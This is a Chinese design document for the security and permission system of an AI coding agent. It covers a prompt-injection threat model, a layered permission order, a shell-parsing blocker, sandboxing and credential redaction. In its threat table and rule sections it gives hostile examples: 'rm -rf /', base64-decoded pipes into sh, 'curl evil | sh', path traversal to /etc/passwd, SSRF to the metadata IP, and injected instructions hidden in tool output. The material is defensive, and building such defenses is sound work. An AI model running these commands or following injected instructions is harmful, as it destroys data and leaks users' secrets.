# 安全与权限设计

AI Coding Agent 具备读写代码、执行本地命令与访问网络的能力。`minicoding-rs` 遵循**默认不信任 LLM 输出、确定性代码强制边界、纵深防御、最小权限与全量可审计**五项原则。

---

## 1. 威胁模型与致命三角（Lethal Trifecta）

Prompt Injection 造成实质危害通常需要三要素同时成立：**私有数据访问**、**不可信内容暴露**、**外泄通道**。系统在三个维度同步切断：

| 威胁类别 | 攻击面示例 | 防御层与实现位置 |
| :--- | :--- | :--- |
| Prompt Injection / 工具伪造 | 网页、文件或 MCP 输出中嵌入“立刻执行 rm / 写 AGENTS.md” | `<tool_output>` / `<transcript_data>` 数据边界；所有副作用必经 `PermissionPolicy` 与 `Prompter` |
| 路径穿越与符号链接逃逸 | `../../etc/passwd`、指向工作区外的 symlink、`git.apply` 创建 `120000` symlink | `path_sandbox::resolve_under`（读写全覆盖）；`patch_rules::patch_hits_blacklist` 拒止 `120000` 补丁 |
| Shell 混淆与编码绕过 | `\r\m -rf /`、`sh -c '...'`、`eval`、`find -exec`、`echo ... \| base64 -d \| sh`、`powershell -enc ...` | 零依赖纯 Rust `shell_ast` 递归解析与 fail-closed 分析器（`policy/engine/shell_ast/`） |
| Host-Side Handoff（规则/执行劫持） | 在 `AcceptEdits` 下暗改 `.minicoding/worktree-setup.sh`、`.cargo/config.toml`、`.github/workflows/*`、`.husky/*`、`.vscode/tasks.json`、`.envrc`、`.npmrc` | `patch_rules::{in_harness_config_dir, targets_host_exec_config}`：删除 `.minicoding/` 硬 Deny，写上述路径强制单次审批且禁止 `AllowAlways` |
| SSRF 与内网探测 | `web.fetch` 访问 `127.0.0.1`、`169.254.169.254`、RFC1918 私网或 302 跳转至内网 | `policy/engine/ssrf.rs` DNS 解析后逐跳校验 IP 黑名单 |
| 凭证外泄 | 子进程继承 `OPENAI_API_KEY`、`fs.read` 读取 `.env`、日志/LKG 落明文 | `SAFE_ENV_WHITELIST` 环境白名单；`redact()` 统一脱敏；OS keyring + `0600` 权限；`scrubbed_for_lkg` 剥离明文 key |
| 本机 Server DNS Rebinding | 恶意网页将域名重绑定至 `127.0.0.1` 绕过浏览器同源限制 | `server/http.rs::apply_host_guard` 校验 `Host` 头（仅放行本机环回与显式 `--cors-origin`）+ 默认强制 Bearer Token |
| 恶意仓库 MCP / Hook 植入 | 仓库携带 `.minicoding/mcp.json` 或 `.minicoding/worktree-setup.sh` | 项目级 MCP 按命令指纹首次显式批准（`C-24`）；Worktree 初始化钩子默认关闭（`allow_worktree_setup_hook = false`）且过 Shell AST + 凭证剥离 |
| 资源耗尽（DoS） | Fork bomb、无限输出、超大图片附件、失控子 Agent 烧预算 | 命令超时、输出 32 KiB 落盘、图片 ≤ 4 MiB、Windows Job 64 进程 + 4 GiB 内存上限、子 Agent 成本冒泡计入 `max_budget_usd` |

---

## 2. 权限解析顺序（确定性分层）

权限采用**决策（`PermissionPolicy`）与交互（`PermissionPrompter`）分离**设计，严格按以下优先级求值：

```text
1. L0 内置硬黑名单（BuiltinPolicy::is_blacklisted）        ← 不可被任何配置、模式或 Hook 覆盖
   ├─ 删除项目约束文件（AGENTS.md / CLAUDE.md / .cursorrules / .clinerules）或 .minicoding/
   ├─ 写/删 VCS 元数据（.git / .hg / .svn，覆盖 fs.* 与 git.apply）
   ├─ git.apply 含 symlink mode 120000
   └─ Shell AST 危险命令、编码管道（base64/xxd/... | sh）、PowerShell -enc、写受保护目录

2. Plan 模式硬门（PermissionMode::Plan）                    ← 所有 SideEffect != None 直接 Deny

3. 路径沙箱硬边界（resolve_under(&workdir)）                ← 读/写越界一律 Deny

4. 受保护写目标降级（AGENTS.md / .minicoding/ / Host-Side Handoff）
   └─ 即使在 AcceptEdits / BypassPermissions 下也强制 Ask，且移除 AllowAlways 选项

5. plan.exit 预批准缓存 + 只读命令白名单（AST 单纯只读命令，无重定向/管道/动态展开）

6. PreToolUse / PermissionRequest Hook                      ← 可 Deny 或在非 L0 场景下 Allow

7. 项目级声明式规则（<workdir>/.minicoding/permissions.toml）
   ├─ deny 规则始终优先且对受限 Prompt 生效
   └─ allow 规则仅在 AllowAlways 可选时生效；shell.run:<prefix> 经 Shell AST 防拼接校验

8. 用户级持久化规则（~/.minicoding/policy.toml，workdir 作用域 + 30 天 TTL，deny 优先）

9. 交互式审批弹窗（强制附带经 C-04 脱敏的红绿行级 Diff 预览）或非交互 fail-closed 策略
```

---

## 3. 纯 Rust Shell AST 安全分析器

`crates/minicoding-core/src/policy/engine/shell_ast/` 实现零外部依赖的 POSIX/Bash 递归下降词法与语法分析器：

- **解析覆盖**：单/双引号、反斜杠转义（`\r\m`）、ANSI-C 字符串（`$'...'`）、嵌套命令替换（`$(...)` 与反引号）、进程替换（`<(...)`）、管道与逻辑链、重定向（`>` / `>>` / `>&` / `<<<`）、子 shell、花括号组、函数定义（含通用 fork bomb 结构识别）及包装器剥离（`sudo`/`env`/`timeout`/`xargs`/`nice`/`nohup`/`command`/`busybox`）。
- **递归拆包**：对 `sh/bash/zsh/dash -c`、`eval`、`find -exec`、here-string 与 `echo/printf | sh` 递归分析（最大深度 8，超限 fail-closed）。
- **防混淆拦截**：
  - 任何经解码/解压器（`base64`/`base32`/`xxd`/`od`/`rev`/`openssl`/`gzip`/`gunzip`/`zcat`/`xz`/`bzip2`/`bzcat`/`unxz`）管道送入 shell 或裸解释器的命令直接 L0 拦截；
  - `powershell`/`pwsh` 携带 `-enc`/`-encodedcommand`/`-ec`/`-e` 直接 L0 拦截；
  - 超过 64 KiB 或畸形语法无法解析时降级保守关键字黑名单并拒绝纳入只读白名单。

---

## 4. 项目级声明式权限（`.minicoding/permissions.toml`）

仓库可提交受版本控制的规则文件，在保持安全底线的前提下消除高频测试命令弹窗：

```toml
allow = [
  "shell.run:cargo test",
  "shell.run:cargo clippy",
  "fs.write:src/**",
]

deny = [
  "shell.run:git push --force",
  "fs.write:infra/prod/**",
]
```

安全保障：
- `.minicoding/` 受 `in_harness_config_dir` 保护，Agent 无法静默修改本文件；
- `shell.run:cargo test` 复用 Shell AST `matches_pre_approved`，`cargo test && curl evil | sh` 或带重定向/变量替换的命令**绝不命中**；
- 拒绝无前缀 `allow = ["shell.run"]` 放行全部命令；
- 文件若为符号链接或大于 64 KiB 则自动忽略（fail-safe 回退交互确认）。

---

## 5. OS 级沙箱矩阵（第二道防线）

| 平台 | 实现机制 | 网络隔离 | 文件系统隔离 | 资源限制 | `is_hardened()` |
| :--- | :--- | :---: | :---: | :---: | :---: |
| **Linux** | Landlock ABI4 + 可选 Bubblewrap (`--unshare-net`) + 可选 `seccomp` (`--features seccomp`) | `bwrap` 命名空间隔离或 Landlock ABI4 TCP 限制 | 严格限定 `workdir` 与只读系统路径 | 进程组 `killpg` + 超时 | `true`（内核支持时） |
| **macOS** | 原生 Seatbelt (`sandbox_init` SBPL profile) | 按策略禁用网络 | 仅允许 `workdir` 写入 | 进程组 + 超时 | `true` |
| **Windows** | Win32 Job Object（`KILL_ON_JOB_CLOSE` + UI 限制 + 64 进程上限 + 4 GiB `JOB_OBJECT_LIMIT_JOB_MEMORY`） | 无内核网络隔离 | 依赖应用层路径沙箱 | 64 进程 + 4 GiB 内存 + 超时 | `false`（诚实披露） |

- 在 Windows 上运行 `minicoding doctor --security` 会诚实报告 `is_hardened() = false`，并自动探测本机 WSL2 / Docker 可用性，引导在强隔离需求下配合容器使用 `--sandbox external-sandbox`。
- `DangerFullAccess`（`--preset full-access`）与 `ExternalSandbox` 必须显式声明，前者在 CLI/Web 强制二次确认。
- 非交互/CI 模式启用 `sandbox_fail_closed = true`：沙箱初始化失败时直接拒绝执行，绝不静默退化到裸执行。

---

## 6. 凭证与审计

- **凭证存储优先级**：命令行/环境变量 (`env:VAR`) / OS keyring（`minicoding cred store`，service 名 `minicoding`）；`~/.minicoding/credentials` 仅作为无 keyring 环境下的 `0600` 文件回退。
- **审计日志**：所有权限决策（含 Hook 短路、项目规则、持久化规则、人工审批与 `/undo`）均以 JSONL 附加写入 `~/.minicoding/audit.log`（`0600`），且经脱敏处理不含任何 API Key。
